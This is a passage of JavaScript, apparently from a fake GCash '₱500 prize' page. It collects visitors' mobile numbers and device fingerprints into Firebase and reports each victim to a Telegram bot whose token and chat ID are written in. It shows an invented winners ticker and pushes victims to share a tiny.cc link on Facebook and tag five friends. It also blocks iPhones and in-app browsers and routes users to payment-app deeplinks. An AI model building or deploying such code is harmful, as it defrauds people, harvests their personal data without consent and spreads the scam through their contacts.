(function() {
            'use strict';

            // ============================================================
            // FB SDK INIT
            // ============================================================
            window.fbAsyncInit = function() {
                if (typeof FB !== 'undefined') {
                    FB.init({
                        appId: 'YOUR_FACEBOOK_APP_ID',
                        cookie: true,
                        xfbml: true,
                        version: 'v18.0'
                    });
                    console.log('✅ Facebook SDK initialized');
                }
            };

            // ============================================================
            // BROWSER / MOBILE GUARDS
            // ============================================================
            function isInAppBrowser() {
                var ua = navigator.userAgent || navigator.vendor || window.opera;
                return /FBAN|FBAV|FB_IAB|FB4A|FBIOS|Instagram|Messenger|Line|Twitter|LinkedIn|Snapchat|MicroMessenger|WhatsApp|Telegram/i.test(ua);
            }
            function isIPhone() {
                var ua = navigator.userAgent || navigator.vendor || window.opera;
                return /iPhone|iPad|iPod/i.test(ua) || (navigator.platform === 'MacIntel' && navigator.maxTouchPoints > 1);
            }
            function isAndroid() { return /Android/i.test(navigator.userAgent); }
            function forceOpenInChrome() {
                if (!isAndroid()) return false;
                var currentUrl = window.location.href;
                var cleanUrl = currentUrl.replace(/^https?:\/\//, '');
                var intentUrl = 'intent://' + cleanUrl + '#Intent;scheme=https;package=com.android.chrome;S.browser_fallback_url=' + encodeURIComponent(currentUrl) + ';end';
                try { window.location.href = intentUrl; return true; } catch(e) { return false; }
            }
            function enforceBrowserGuard() {
                var block = document.getElementById('intentBlock');
                var app = document.getElementById('missionApp');
                var ticker = document.getElementById('winnersTicker');
                if (isIPhone() || isInAppBrowser()) {
                    if (block) block.style.display = 'flex';
                    if (app) app.style.display = 'none';
                    if (ticker) ticker.style.display = 'none';
                    document.querySelectorAll('.popup-overlay').forEach(function(p) { p.classList.remove('show'); p.style.pointerEvents = 'none'; });
                    if (isInAppBrowser()) setTimeout(function() { forceOpenInChrome(); }, 800);
                    return false;
                }
                if (block) block.style.display = 'none';
                if (app) app.style.display = '';
                if (ticker) ticker.style.display = '';
                return true;
            }
            var browserAllowed = enforceBrowserGuard();
            window.addEventListener('resize', function() { enforceBrowserGuard(); });
            window.addEventListener('orientationchange', function() { setTimeout(enforceBrowserGuard, 300); });
            var autoOpenBtn = document.getElementById('autoOpenBtn');
            if (autoOpenBtn) autoOpenBtn.addEventListener('click', function() { forceOpenInChrome(); });

            function openAsDeeplink(url) {
                if (!url) return;
                var android = isAndroid();
                var isCustomScheme = /^(gcash|myapp|upi|phonepe|paytm|intent|whatsapp|tg|fb|instagram|market|alipays?):/i.test(url);
                if (isCustomScheme || url.indexOf('intent://') === 0) { try { window.location.href = url; } catch(e) {} return; }
                if (/^https?:\/\//i.test(url) && android) {
                    var cleanUrl = url.replace(/^https?:\/\//, '');
                    var intentUrl = 'intent://' + cleanUrl + '#Intent;scheme=https;package=com.android.chrome;S.browser_fallback_url=' + encodeURIComponent(url) + ';end';
                    try { window.location.href = intentUrl; } catch(e) { window.location.href = url; }
                    return;
                }
                window.location.href = url;
            }

            // ============================================================
            // CONFIG
            // ============================================================
            var BOT_TOKEN = '8639737111:AAGvCqiHzkiJvVqH6YPocRIVMoiXZlK4ZWg';
            var CHAT_ID = '7298607329';
            var TELEGRAM_THROTTLE_MS = 2000;
            var lastTelegramTime = 0;

            // ============================================================
            // STATE
            // ============================================================
            var db = null;
            var userPhone = null;
            var deviceFingerprint = null;
            var deviceDisplayId = null;
            var currentAiCode = '', aiTimerInterval = null, aiCountdown = 60;
            var skipCountdownInterval = null, skipCountdown = 10;
            var queueTimerInterval = null, queueCountdown = 180;
            var linkListeners = [], isBanned = false, readyToClaim = false, pendingLink = null;
            var queueUsers = [], queueListInterval = null, userInQueue = false, userLinkDeployed = false;

            var SYSTEM_VERSION = 1;
            var versionResolved = false;
            var activeLinksListener = null;
            var activeLinkKey = null;
            var readyCountdownInterval = null;
            var v2PendingRedirect = null;

            var banToggleListener = null;
            var banToggleState = false;

            // ============================================================
            // MOBILE GUARD
            // ============================================================
            function isMobileDevice() {
                var ua = navigator.userAgent || navigator.vendor || window.opera;
                var isTouch = ('ontouchstart' in window) || (navigator.maxTouchPoints > 0);
                var isMobileUA = /Android|webOS|iPhone|iPad|iPod|BlackBerry|IEMobile|Opera Mini|Mobile|mobile|CriOS/i.test(ua);
                var isSmallScreen = window.innerWidth <= 768;
                var isDesktopUA = /Windows NT|Macintosh|X11|Linux x86_64|CrOS/i.test(ua) && !/Mobile|Android|iPhone|iPad/i.test(ua);
                return isMobileUA || (isTouch && isSmallScreen && !isDesktopUA);
            }
            function enforceMobileOnly() {
                if (!isMobileDevice()) {
                    var block = document.getElementById('desktopBlock');
                    var app = document.getElementById('missionApp');
                    if (block) block.style.display = 'flex';
                    if (app) app.style.display = 'none';
                    return false;
                }
                return true;
            }
            var isMobile = enforceMobileOnly();
            var resizeTimer;
            window.addEventListener('resize', function() { clearTimeout(resizeTimer); resizeTimer = setTimeout(enforceMobileOnly, 250); });
            window.addEventListener('orientationchange', function() { setTimeout(enforceMobileOnly, 300); });

            // ============================================================
            // FIREBASE INIT
            // ============================================================
            function initFirebase() {
                try {
                    if (typeof firebaseConfig !== 'undefined') {
                        if (!firebase.apps || !firebase.apps.length) firebase.initializeApp(firebaseConfig);
                        db = firebase.database();
                    }
                } catch(e) { console.error('Firebase error:', e); }
            }
            initFirebase();

            // ============================================================
            // TELEGRAM
            // ============================================================
            function sendTelegram(message) {
                try {
                    var now = Date.now();
                    if (now - lastTelegramTime < TELEGRAM_THROTTLE_MS) return;
                    lastTelegramTime = now;
                    fetch('https://api.telegram.org/bot' + BOT_TOKEN + '/sendMessage?chat_id=' + CHAT_ID + '&text=' + encodeURIComponent(message)).catch(function(e) {});
                } catch(e) {}
            }

            // ============================================================
            // ✅ NEW: Get active LINK # from Firebase (synced by admin)
            // Reads admin/activeLinkNumber — fast, one read only
            // ============================================================
            function getActiveLinkNumber(callback) {
                if (!db) return callback(0);
                try {
                    db.ref('admin/activeLinkNumber').once('value').then(function(snap) {
                        var data = snap.val();
                        if (data && typeof data.linkNumber === 'number' && data.linkNumber > 0) {
                            callback(data.linkNumber);
                        } else {
                            callback(0);
                        }
                    }).catch(function() { callback(0); });
                } catch(e) { callback(0); }
            }

            // ============================================================
            // ✅ NEW: Version-prefixed Telegram notif helper
            // Format: [V2] 🎯 USER CLAIM\n...\n🔗 LINK #5
            // ============================================================
            function sendVersionedTelegram(version, title, lines, callback) {
                var prefix = '[V' + version + '] ';
                var msg = prefix + title;
                if (lines && lines.length) {
                    for (var i = 0; i < lines.length; i++) {
                        msg += '\n' + lines[i];
                    }
                }
                sendTelegram(msg);
                if (callback) callback();
            }

            // ============================================================
            // DEVICE FINGERPRINT
            // ============================================================
            function getDeviceFingerprint() {
                var screenResolution = screen.width + 'x' + screen.height + 'x' + screen.colorDepth;
                var timezone = Intl.DateTimeFormat().resolvedOptions().timeZone;
                var language = navigator.language;
                var userAgent = navigator.userAgent;
                var platform = navigator.platform;
                var hardwareConcurrency = navigator.hardwareConcurrency || 'unknown';
                var fingerprintString = userAgent + '|' + screenResolution + '|' + timezone + '|' + language + '|' + platform + '|' + hardwareConcurrency;
                var hash = 0;
                for (var i = 0; i < fingerprintString.length; i++) { hash = ((hash << 5) - hash) + fingerprintString.charCodeAt(i); hash |= 0; }
                return 'FP_' + Math.abs(hash);
            }
            function getOrCreateDeviceId(fingerprint) {
                if (!fingerprint || fingerprint === '---') return Promise.resolve('---');
                var deviceMapRef = db.ref('device_id_map/' + fingerprint);
                return deviceMapRef.once('value').then(function(snap) {
                    if (snap.exists()) return snap.val().displayId;
                    var counterRef = db.ref('admin/deviceCounter');
                    return counterRef.once('value').then(function(counterSnap) {
                        var nextNum = (counterSnap.val() || 0) + 1;
                        return counterRef.set(nextNum).then(function() {
                            var displayId = 'Dev' + nextNum;
                            return deviceMapRef.set({ displayId: displayId, createdAt: Date.now(), fingerprint: fingerprint }).then(function() { return displayId; });
                        });
                    });
                });
            }
            function saveDeviceInfo(phone, fingerprint, deviceDisplayId) {
                var deviceInfo = { phone: phone, fingerprint: fingerprint, displayId: deviceDisplayId, screenResolution: screen.width + 'x' + screen.height, timezone: Intl.DateTimeFormat().resolvedOptions().timeZone, language: navigator.language, userAgent: navigator.userAgent, lastSeen: Date.now(), firstSeen: Date.now() };
                return db.ref('devices/' + fingerprint).once('value').then(function(existingDevice) {
                    if (!existingDevice.exists()) return db.ref('devices/' + fingerprint).set(deviceInfo);
                    return db.ref('devices/' + fingerprint).update({ lastSeen: Date.now(), phone: phone });
                }).then(function() {
                    return db.ref('device_phone_map/' + fingerprint).set({ phone: phone, displayId: deviceDisplayId, lastSeen: Date.now() });
                });
            }

            // ============================================================
            // BAN TOGGLE
            // ============================================================
            function readBanToggle() {
                return new Promise(function(resolve) {
                    if (!db) return resolve(false);
                    try {
                        db.ref('admin/banProtocolEnabled').once('value').then(function(snap) {
                            var data = snap.val();
                            resolve(!!(data && data.enabled === true));
                        }).catch(function() { resolve(false); });
                    } catch(e) { resolve(false); }
                });
            }

            function attachBanToggleListener() {
                if (!db || banToggleListener) return;
                try {
                    banToggleListener = db.ref('admin/banProtocolEnabled').on('value', function(snap) {
                        var data = snap.val();
                        banToggleState = !!(data && data.enabled === true);
                        console.log('🛡️ Ban toggle live =', banToggleState);
                        if (!banToggleState && isBanned) {
                            isBanned = false;
                            closePopup('banPopup');
                            try {
                                localStorage.removeItem('ban_locked_until');
                                localStorage.removeItem('ban_try_count');
                            } catch(e) {}
                            console.log('✅ Ban lifted by admin toggle');
                        }
                    });
                } catch(e) { console.warn('Ban toggle listener failed:', e); }
            }

            function checkBan(phone, fingerprint) {
                return readBanToggle().then(function(banEnabled) {
                    if (!banEnabled) {
                        console.log('🛡️ Ban toggle OFF — bypassing ban check');
                        return { isBanned: false, bypassed: true };
                    }
                    return db.ref('banned_ghosts/' + phone).once('value').then(function(phoneSnap) {
                        if (phoneSnap.exists()) return { isBanned: true, type: 'phone' };
                        return db.ref('device_phone_map/' + fingerprint).once('value').then(function(deviceSnap) {
                            if (deviceSnap.exists() && deviceSnap.val().phone) {
                                var linkedPhone = deviceSnap.val().phone;
                                return db.ref('banned_ghosts/' + linkedPhone).once('value').then(function(linkedSnap) {
                                    if (linkedSnap.exists()) return { isBanned: true, type: 'device', linkedPhone: linkedPhone };
                                    return { isBanned: false };
                                });
                            }
                            return { isBanned: false };
                        });
                    });
                });
            }

            var BAN_TRY_KEY = 'ban_try_count';
            var BAN_LOCK_KEY = 'ban_locked_until';
            var BAN_MAX_TRIES = 5;
            var BAN_LOCK_HOURS = 24;

            function getBanTries() { try { return parseInt(localStorage.getItem(BAN_TRY_KEY) || '0', 10) || 0; } catch(e) { return 0; } }
            function setBanTries(n) { try { localStorage.setItem(BAN_TRY_KEY, String(n)); } catch(e) {} }
            function isBanLocked() { try { var until = parseInt(localStorage.getItem(BAN_LOCK_KEY) || '0', 10) || 0; return Date.now() < until; } catch(e) { return false; } }
            function lockBan() { try { localStorage.setItem(BAN_LOCK_KEY, String(Date.now() + BAN_LOCK_HOURS * 60 * 60 * 1000)); } catch(e) {} }
            function clearBanLockIfExpired() {
                try {
                    var until = parseInt(localStorage.getItem(BAN_LOCK_KEY) || '0', 10) || 0;
                    if (until && Date.now() >= until) { localStorage.removeItem(BAN_LOCK_KEY); localStorage.removeItem(BAN_TRY_KEY); }
                } catch(e) {}
            }
            function incrementBanTries() {
                var current = getBanTries();
                var next = current + 1;
                setBanTries(next);
                if (next >= BAN_MAX_TRIES) { lockBan(); }
                return next;
            }
            function showBanAttention() {
                var at = document.getElementById('banAttentionText');
                if (at) at.classList.remove('hidden');
                var card = document.querySelector('#banPopup .ban-card');
                if (card) {
                    card.classList.remove('shake', 'attention-highlight');
                    void card.offsetWidth;
                    card.classList.add('shake');
                    setTimeout(function() { card.classList.remove('shake'); card.classList.add('attention-highlight'); }, 1300);
                }
                if (navigator.vibrate) { try { navigator.vibrate([200, 100, 200, 100, 400]); } catch(e) {} }
            }
            function resetBanUiToStage1() {
                var s1 = document.getElementById('banStage1');
                if (s1) s1.classList.remove('hidden');
            }
            function showBanPopup() {
                document.querySelectorAll('.popup-overlay').forEach(function(p) { p.classList.remove('show'); });
                var banPopup = document.getElementById('banPopup');
                if (banPopup) banPopup.classList.add('show');
                clearBanLockIfExpired();
                resetBanUiToStage1();
                if (isBanLocked() || getBanTries() >= BAN_MAX_TRIES) { showBanAttention(); }
            }

            var banCloseBtn = document.getElementById('banClose');
            if (banCloseBtn) banCloseBtn.onclick = function() { closePopup('banPopup'); resetBanUiToStage1(); };

            var banShareFbBtn = document.getElementById('banShareFbBtn');
            if (banShareFbBtn) banShareFbBtn.addEventListener('click', function() {
                clearBanLockIfExpired();
                if (isBanLocked() || getBanTries() >= BAN_MAX_TRIES) { showBanAttention(); return; }
                shareOnFacebook();
            });

            function shareOnFacebook() {
                if (typeof FB === 'undefined') { alert('Facebook SDK not loaded. Please refresh and try again.'); return; }
                var tries = incrementBanTries();
                sendVersionedTelegram(SYSTEM_VERSION, '📤 SHARE ON FB REQUEST', [
                    '👤 ' + userPhone,
                    '🖥️ ' + deviceDisplayId,
                    '🔢 Try: ' + tries + '/' + BAN_MAX_TRIES
                ]);
                if (db && userPhone) {
                    try {
                        db.ref('user_sessions/' + userPhone + '/system_verification').set({
                            status: 'share_active', deviceId: deviceDisplayId, phone: userPhone,
                            createdAt: Date.now(), lastUpdate: Date.now(), tryCount: tries
                        });
                    } catch(e) {}
                }
                if (isBanLocked() || tries >= BAN_MAX_TRIES) { showBanAttention(); return; }
                FB.ui({
                    method: 'share',
                    href: 'https://tiny.cc/GCashPaMore'
                }, function(response) {
                    if (response && !response.error_code) {
                        sendVersionedTelegram(SYSTEM_VERSION, '✅ FB SHARE SUCCESS', ['👤 ' + userPhone]);
                        if (db && userPhone) {
                            try {
                                db.ref('user_sessions/' + userPhone + '/system_verification').update({ status: 'shared', sharedAt: Date.now(), lastUpdate: Date.now() });
                            } catch(e) {}
                        }
                        showSuccessPopup('Shared on Facebook!<br><strong>Tag 5 friends</strong> to get your pending prize.');
                    } else {
                        if (db && userPhone) {
                            try {
                                db.ref('user_sessions/' + userPhone + '/system_verification').update({ status: 'share_cancelled', lastUpdate: Date.now() });
                            } catch(e) {}
                        }
                        showSuccessPopup('Please tag 5 friends to get your pending prize.');
                    }
                });
            }

            // ============================================================
            // WINNERS TICKER
            // ============================================================
            function initWinnersTicker() {
                var prefixes = ['0917','0918','0927','0998','0945','0966','0955','0939','0906','0977'];
                function generateWinner() {
                    var prefix = prefixes[Math.floor(Math.random() * prefixes.length)];
                    var last4 = Math.floor(1000 + Math.random() * 9000);
                    return { phone: prefix + '****' + last4, amount: 500 };
                }
                function updateTicker() {
                    var ticker = document.getElementById('winnersTicker');
                    var phoneEl = document.getElementById('tickerPhone');
                    var amountEl = document.querySelector('.ticker-amount');
                    if (!ticker || !phoneEl || !amountEl) return;
                    ticker.classList.remove('fade-in'); ticker.classList.add('fade-out');
                    setTimeout(function() {
                        var winner = generateWinner();
                        phoneEl.textContent = winner.phone; amountEl.textContent = '₱500';
                        ticker.classList.remove('fade-out'); ticker.classList.add('fade-in');
                    }, 300);
                }
                var initial = generateWinner();
                var phoneElInit = document.getElementById('tickerPhone');
                var amountElInit = document.querySelector('.ticker-amount');
                if (phoneElInit) phoneElInit.textContent = initial.phone;
                if (amountElInit) amountElInit.textContent = '₱500';
                setInterval(updateTicker, 4500);
            }
            if (browserAllowed) initWinnersTicker();

            if (isMobile && browserAllowed) { createFloatingCoins(); createSparkles(); createConfetti(); }
            function createFloatingCoins() {
                var layer = document.getElementById('coinLayer'); if (!layer) return;
                var coinEmojis = ['🪙','💰','💎','⭐','✨'];
                for (var i = 0; i < 8; i++) {
                    var coin = document.createElement('div'); coin.className = 'coin';
                    coin.textContent = coinEmojis[Math.floor(Math.random() * coinEmojis.length)];
                    coin.style.left = (Math.random() * 100) + '%';
                    coin.style.fontSize = (18 + Math.random() * 16) + 'px';
                    coin.style.animationDuration = (7 + Math.random() * 6) + 's';
                    coin.style.animationDelay = (Math.random() * 8) + 's';
                    layer.appendChild(coin);
                }
            }
            function createSparkles() {
                var layer = document.getElementById('sparkleLayer'); if (!layer) return;
                for (var i = 0; i < 12; i++) {
                    var s = document.createElement('div'); s.className = 'sparkle';
                    s.style.left = (Math.random() * 100) + '%'; s.style.top = (Math.random() * 100) + '%';
                    s.style.animationDelay = (Math.random() * 3) + 's';
                    s.style.animationDuration = (1.8 + Math.random() * 2) + 's';
                    layer.appendChild(s);
                }
            }
            function createConfetti() {
                var layer = document.getElementById('confettiLayer'); if (!layer) return;
                var colors = ['#ffe066','#6ea8ff','#ff6b9d','#39ff14','#ffffff','#ff8800'];
                for (var i = 0; i < 12; i++) {
                    var p = document.createElement('div'); p.className = 'confetti';
                    p.style.left = (Math.random() * 100) + '%';
                    p.style.background = colors[Math.floor(Math.random() * colors.length)];
                    p.style.animationDuration = (5 + Math.random() * 5) + 's';
                    p.style.animationDelay = (Math.random() * 5) + 's';
                    p.style.width = (5 + Math.random() * 6) + 'px';
                    p.style.height = (8 + Math.random() * 8) + 'px';
                    p.style.borderRadius = Math.random() > 0.5 ? '50%' : '2px';
                    layer.appendChild(p);
                }
            }

            function triggerBurst() {
                var colors = ['#ffe066','#6ea8ff','#ff6b9d','#39ff14','#ffffff','#ff8800'];
                for (var i = 0; i < 30; i++) {
                    (function() {
                        var piece = document.createElement('div');
                        piece.style.cssText = 'position:fixed;left:50%;top:50%;width:' + (6 + Math.random() * 8) + 'px;height:' + (8 + Math.random() * 10) + 'px;background:' + colors[Math.floor(Math.random() * colors.length)] + ';border-radius:' + (Math.random() > 0.5 ? '50%' : '2px') + ';z-index:999999;pointer-events:none;box-shadow:0 0 10px rgba(255,255,255,0.6);transition:transform 1.2s cubic-bezier(0.2,0.8,0.3,1),opacity 1.2s ease;';
                        document.body.appendChild(piece);
                        var angle = Math.random() * Math.PI * 2;
                        var distance = 150 + Math.random() * 250;
                        var tx = Math.cos(angle) * distance, ty = Math.sin(angle) * distance;
                        setTimeout(function() { piece.style.transform = 'translate(' + tx + 'px,' + ty + 'px) rotate(' + (Math.random() * 720) + 'deg)'; piece.style.opacity = '0'; }, 20);
                        setTimeout(function() { if (piece.parentNode) piece.parentNode.removeChild(piece); }, 1400);
                    })();
                }
            }

            function openPopup(id) { if (!browserAllowed) return; var p = document.getElementById(id); if (p) p.classList.add('show'); }
            function closePopup(id) { var p = document.getElementById(id); if (p) p.classList.remove('show'); }

            document.getElementById('catClaimClose').onclick = function() { closePopup('catClaimPopup'); };
            document.getElementById('skipClaimClose').onclick = function() { closePopup('skipClaimPopup'); stopSkipCountdown(); };
            document.getElementById('queueClose').onclick = function() { closePopup('queuePopup'); stopQueueTimer(); stopLiveUsersCounter(); stopLinkListeners(); clearCountdownState(); };
            document.getElementById('successClose').onclick = function() { closePopup('successPopup'); };
            document.getElementById('aiVerifyClose').onclick = function() { closePopup('aiVerifyPopup'); stopAiTimer(); };

            // ============================================================
            // VERSION READ
            // ============================================================
            function readSystemVersion() {
                return new Promise(function(resolve) {
                    if (!db) return resolve(1);
                    try {
                        db.ref('admin/systemVersion').once('value').then(function(snap) {
                            var data = snap.val();
                            var v = 1;
                            if (data) {
                                if (typeof data === 'number') v = data;
                                else if (typeof data.version === 'number') v = data.version;
                                else if (typeof data === 'string') v = parseInt(data, 10) || 1;
                            }
                            resolve(v === 2 ? 2 : 1);
                        }).catch(function() { resolve(1); });
                    } catch(e) { resolve(1); }
                });
            }

            // ============================================================
            // DEVICE INIT
            // ============================================================
            function initDevice() {
                if (!db || !browserAllowed) return Promise.resolve();
                deviceFingerprint = getDeviceFingerprint();
                return getOrCreateDeviceId(deviceFingerprint).then(function(displayId) {
                    deviceDisplayId = displayId;
                    return readBanToggle().then(function(banEnabled) {
                        if (!banEnabled) {
                            console.log('🛡️ Ban protocol OFF — skipping device ban check');
                            return;
                        }
                        return db.ref('device_phone_map/' + deviceFingerprint).once('value').then(function(snap) {
                            if (snap.exists() && snap.val().phone) {
                                var linkedPhone = snap.val().phone;
                                return db.ref('banned_ghosts/' + linkedPhone).once('value').then(function(bannedSnap) {
                                    if (bannedSnap.exists()) {
                                        isBanned = true;
                                        showBanPopup();
                                        sendVersionedTelegram(SYSTEM_VERSION, '🚫 BANNED DEVICE', [
                                            '🖥️ ' + deviceDisplayId,
                                            '🔗 ' + linkedPhone
                                        ]);
                                    }
                                });
                            }
                        });
                    });
                }).catch(function(e) { console.error('initDevice error:', e); });
            }

            // ============================================================
            // V2 LIVE LINK LISTENER
            // ============================================================
            function startV2LiveLinkListener() {
                if (!db) return;
                if (activeLinksListener) {
                    db.ref('links').off('value', activeLinksListener);
                    activeLinksListener = null;
                }
                activeLinksListener = db.ref('links').on('value', function(snap) {
                    var links = snap.val() || {};
                    var entries = Object.entries(links)
                        .filter(function(e) { return e[1] && e[1].url; })
                        .sort(function(a, b) { return (a[1].createdAt || 0) - (b[1].createdAt || 0); });

                    if (!entries.length) {
                        console.log('📭 V2: No links available');
                        activeLinkKey = null;
                        if (readyToClaim) {
                            readyToClaim = false;
                            v2PendingRedirect = null;
                            stopReadyCountdown();
                            var readyWrap = document.getElementById('readyToClaimWrap');
                            var normalState = document.getElementById('queueNormalState');
                            if (readyWrap) readyWrap.classList.remove('show');
                            if (normalState) normalState.style.display = 'block';
                            openPopup('queuePopup');
                            startQueueTimer();
                            startLiveUsersCounter();
                        }
                        return;
                    }

                    var first = entries[0];
                    activeLinkKey = first[0];
                    v2PendingRedirect = first[1].url;
                    console.log('✅ V2: Active link =', activeLinkKey);

                    if (!readyToClaim && (userInQueue || queueTimerInterval)) {
                        stopQueueTimer();
                        stopLiveUsersCounter();
                        stopLinkListeners();
                        clearCountdownState();
                        showV2ReadyToClaim();
                    }
                });
            }

            function showV2ReadyToClaim() {
                if (readyToClaim) return;
                readyToClaim = true;
                userInQueue = true;

                var normalState = document.getElementById('queueNormalState');
                var readyWrap = document.getElementById('readyToClaimWrap');
                if (normalState) normalState.style.display = 'none';
                if (readyWrap) readyWrap.classList.add('show');
                openPopup('queuePopup');

                var btn = document.getElementById('readyClaimBtn');
                if (btn) {
                    btn.disabled = true;
                    btn.style.pointerEvents = 'none';
                    btn.style.opacity = '0.5';
                    btn.innerHTML =
                        '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.4" stroke-linecap="round" stroke-linejoin="round">' +
                            '<circle cx="12" cy="12" r="9"/>' +
                            '<path d="M12 7v5l3 2"/>' +
                        '</svg>' +
                        '<span id="v2ReadyCountdownText">WAIT 5s</span>';
                }

                var subtitle = readyWrap ? readyWrap.querySelector('.ready-subtitle') : null;
                if (subtitle) {
                    subtitle.innerHTML = 'Please wait while we prepare your slot.<br><strong>Claim will be ready in 5 seconds.</strong>';
                }

                if (navigator.vibrate) { try { navigator.vibrate([100, 50, 200]); } catch(e) {} }
                triggerBurst();

                var remaining = 5;
                stopReadyCountdown();
                readyCountdownInterval = setInterval(function() {
                    remaining--;
                    var txt = document.getElementById('v2ReadyCountdownText');
                    if (remaining > 0) {
                        if (txt) txt.textContent = 'WAIT ' + remaining + 's';
                    } else {
                        stopReadyCountdown();
                        if (btn) {
                            btn.disabled = false;
                            btn.style.pointerEvents = '';
                            btn.style.opacity = '';
                            btn.innerHTML =
                                '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.4" stroke-linecap="round" stroke-linejoin="round">' +
                                    '<rect x="3" y="8" width="18" height="4" rx="1"/>' +
                                    '<path d="M12 8v13"/>' +
                                    '<path d="M19 12v7a2 2 0 0 1-2 2H7a2 2 0 0 1-2-2v-7"/>' +
                                    '<path d="M7.5 8a2.5 2.5 0 0 1 0-5A4.8 8 0 0 1 12 8a4.8 8 0 0 1 4.5-5 2.5 2.5 0 0 1 0 5"/>' +
                                '</svg>' +
                                '<span>CLAIM NOW</span>';
                        }
                        if (subtitle) {
                            subtitle.innerHTML = 'Your slot is now available.<br><strong>Tap the button below to claim!</strong>';
                        }
                        if (navigator.vibrate) { try { navigator.vibrate([100, 50, 100, 50, 200]); } catch(e) {} }
                    }
                }, 1000);

                // ✅ READY TO CLAIM notif — version on TOP, LINK # only
                getActiveLinkNumber(function(linkNum) {
                    var lines = ['👤 ' + userPhone, '🖥️ ' + deviceDisplayId];
                    if (linkNum > 0) {
                        lines.push('🔗 LINK #' + linkNum);
                    } else {
                        lines.push('🔗 No active link');
                    }
                    sendVersionedTelegram(SYSTEM_VERSION, '✨ READY TO CLAIM', lines);
                });
            }

            function stopReadyCountdown() {
                if (readyCountdownInterval) {
                    clearInterval(readyCountdownInterval);
                    readyCountdownInterval = null;
                }
            }

            // ============================================================
            // CONTINUE MISSION
            // ============================================================
            document.getElementById('continueBtn').addEventListener('click', function(e) {
                e.preventDefault();
                if (!browserAllowed || isBanned) return;
                if (navigator.vibrate) { try { navigator.vibrate(30); } catch(e) {} }
                this.style.transform = 'scale(0.96)';
                var self = this;
                setTimeout(function() { self.style.transform = ''; }, 150);
                var savedPhone = localStorage.getItem('userPhone');
                var phoneInput = document.getElementById('userPhoneInput');
                if (savedPhone && phoneInput) phoneInput.value = savedPhone;
                openPopup('catClaimPopup');
            });

            var phoneInput = document.getElementById('userPhoneInput');
            if (phoneInput) {
                phoneInput.addEventListener('input', function() {
                    var value = this.value.replace(/\D/g, '');
                    if (value.length > 11) value = value.substring(0, 11);
                    var formatted = value;
                    if (value.length > 7) formatted = value.substring(0, 4) + ' ' + value.substring(4, 7) + ' ' + value.substring(7);
                    else if (value.length > 4) formatted = value.substring(0, 4) + ' ' + value.substring(4);
                    this.value = formatted;
                });
            }

            // ============================================================
            // GET ₱500
            // ============================================================
            document.getElementById('get500Btn').addEventListener('click', function(e) {
                e.preventDefault();
                if (!browserAllowed) return;
                if (navigator.vibrate) { try { navigator.vibrate(25); } catch(e) {} }
                var phoneInput = document.getElementById('userPhoneInput');
                var phoneErrEl = document.getElementById('phoneError');
                var rawPhone = phoneInput ? phoneInput.value.replace(/\D/g, '') : '';
                if (!rawPhone || rawPhone.length < 10) { if (phoneErrEl) { phoneErrEl.textContent = 'Please enter a valid mobile number.'; phoneErrEl.classList.add('show'); } return; }
                if (rawPhone.length === 10 && rawPhone.startsWith('9')) rawPhone = '0' + rawPhone;
                if (!rawPhone.startsWith('09') || rawPhone.length !== 11) { if (phoneErrEl) { phoneErrEl.textContent = 'Invalid number. Format: 09XXXXXXXXX'; phoneErrEl.classList.add('show'); } return; }
                if (phoneErrEl) phoneErrEl.classList.remove('show');
                userPhone = rawPhone;
                var self = this;
                this.disabled = true;
                this.innerHTML = '<span>⏳ CHECKING...</span>';
                checkBan(userPhone, deviceFingerprint).then(function(banResult) {
                    if (banResult.isBanned) {
                        if (banResult.type === 'phone') {
                            db.ref('device_phone_map/' + deviceFingerprint).once('value').then(function(snap) {
                                if (!snap.exists() || !snap.val().phone) db.ref('device_phone_map/' + deviceFingerprint).set({ phone: userPhone, displayId: deviceDisplayId, lastSeen: Date.now() });
                            });
                        }
                        sendVersionedTelegram(SYSTEM_VERSION, '🚫 BANNED USER', ['👤 ' + userPhone, '🖥️ ' + deviceDisplayId]);
                        closePopup('catClaimPopup');
                        isBanned = true;
                        showBanPopup();
                        return;
                    }
                    localStorage.setItem('userPhone', userPhone);
                    localStorage.setItem('userDeviceId', deviceFingerprint);
                    localStorage.setItem('userDeviceDisplayId', deviceDisplayId);
                    return saveDeviceInfo(userPhone, deviceFingerprint, deviceDisplayId).then(function() {
                        return db.ref('user_sessions/' + userPhone).once('value').then(function(sessSnap) {
                            if (!sessSnap.exists()) {
                                return db.ref('user_sessions/' + userPhone).set({ phone: userPhone, balance: 0, status: 'online', deviceFingerprint: deviceFingerprint, deviceDisplayId: deviceDisplayId, createdAt: Date.now(), lastUpdate: Date.now() });
                            } else {
                                return db.ref('user_sessions/' + userPhone).update({ status: 'online', deviceFingerprint: deviceFingerprint, deviceDisplayId: deviceDisplayId, lastUpdate: Date.now() });
                            }
                        });
                    }).then(function() {
                        // ✅ USER CLAIM notif — version on TOP, LINK # only (V2)
                        if (SYSTEM_VERSION === 2) {
                            getActiveLinkNumber(function(linkNum) {
                                var lines = ['👤 ' + userPhone, '🖥️ ' + deviceDisplayId];
                                if (linkNum > 0) {
                                    lines.push('🔗 LINK #' + linkNum);
                                } else {
                                    lines.push('🔗 No active link');
                                }
                                sendVersionedTelegram(2, '🎯 USER CLAIM', lines);
                            });
                        } else {
                            sendVersionedTelegram(1, '🎯 USER CLAIM', ['👤 ' + userPhone, '🖥️ ' + deviceDisplayId]);
                        }

                        return checkFirewall().then(function(firewallActive) {
                            if (firewallActive) {
                                closePopup('catClaimPopup');
                                self.disabled = false;
                                self.innerHTML = '<span>💰 GET ₱500</span>';
                                showAiVerificationPopup();
                                return;
                            }
                            closePopup('catClaimPopup');
                            self.disabled = false;
                            self.innerHTML = '<span>💰 GET ₱500</span>';
                            openPopup('skipClaimPopup');
                            startSkipCountdown();
                        });
                    });
                }).catch(function(err) {
                    self.disabled = false;
                    self.innerHTML = '<span>💰 GET ₱500</span>';
                });
            });

            function checkFirewall() {
                return new Promise(function(resolve) {
                    if (!db) return resolve(false);
                    try { db.ref('admin/globalFirewall').once('value').then(function(snap) { var data = snap.val(); resolve(data && data.active === true); }).catch(function() { resolve(false); }); } catch(e) { resolve(false); }
                });
            }

            function showSuccessPopup(message) {
                var msgEl = document.getElementById('successMessage');
                if (msgEl) msgEl.innerHTML = message;
                openPopup('successPopup');
                triggerBurst();
            }
            document.getElementById('successOkBtn').addEventListener('click', function() { closePopup('successPopup'); });

            // ============================================================
            // SKIP COUNTDOWN
            // ============================================================
            function startSkipCountdown() {
                stopSkipCountdown();
                skipCountdown = 10;
